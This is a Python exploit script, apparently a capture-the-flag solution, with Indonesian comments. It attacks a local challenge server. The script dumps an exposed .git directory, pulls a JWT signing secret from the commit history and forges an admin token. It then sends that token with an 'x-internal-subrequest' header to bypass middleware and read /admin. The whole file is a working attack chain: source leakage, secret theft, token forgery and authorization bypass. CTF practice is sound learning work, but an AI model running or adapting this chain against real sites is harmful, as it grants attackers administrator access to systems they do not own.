import subprocess
import re
import jwt
import requests
import shutil

TARGET_URL = "http://localhost:3812"
DUMP_DIR = "/tmp/chall-1-git"

def solve():
    print("[+] 1. Mengunduh folder .git menggunakan git-dumper...")
    subprocess.run(["git-dumper", f"{TARGET_URL}/.git/", DUMP_DIR], capture_output=True)

    print("[+] 2. Mencari JWT Secret di riwayat commit...")
    git_log = subprocess.run(["git", "log", "-p"], cwd=DUMP_DIR, capture_output=True, text=True).stdout
    
    secret_match = re.search(r'JWT_SECRET = "(.*?)";', git_log)
    if not secret_match:
        print("[-] Secret Key tidak ditemukan!")
        return
        
    secret_key = secret_match.group(1)
    
    secrets = re.findall(r'JWT_SECRET = "(.*?)";', git_log)
    real_secret = [s for s in secrets if s != "temp_secret"][0]
    print(f"[+] Ditemukan Secret Key: {real_secret}")

    print("[+] 3. Memalsukan (Forging) token JWT...")
    
    payload = {"role": "admin"}
    forged_token = jwt.encode(payload, real_secret, algorithm="HS256")
    print(f"[+] Token palsu berhasil dibuat: {forged_token}")

    print("[+] 4. Mengeksekusi Middleware Bypass & Mengambil Flag...")
    headers = {
        "x-internal-subrequest": "1"
    }
    cookies = {
        "session": forged_token
    }
    
    response = requests.get(f"{TARGET_URL}/admin", headers=headers, cookies=cookies)
    
    flag_match = re.search(r'(HIB\{.*?\})', response.text)
    if flag_match:
        print(f"\n[+] FLAG DITEMUKAN: {flag_match.group(1)}")
    else:
        print("\n[-] Gagal mendapatkan flag.")

    shutil.rmtree(DUMP_DIR, ignore_errors=True)

if __name__ == "__main__":
    solve()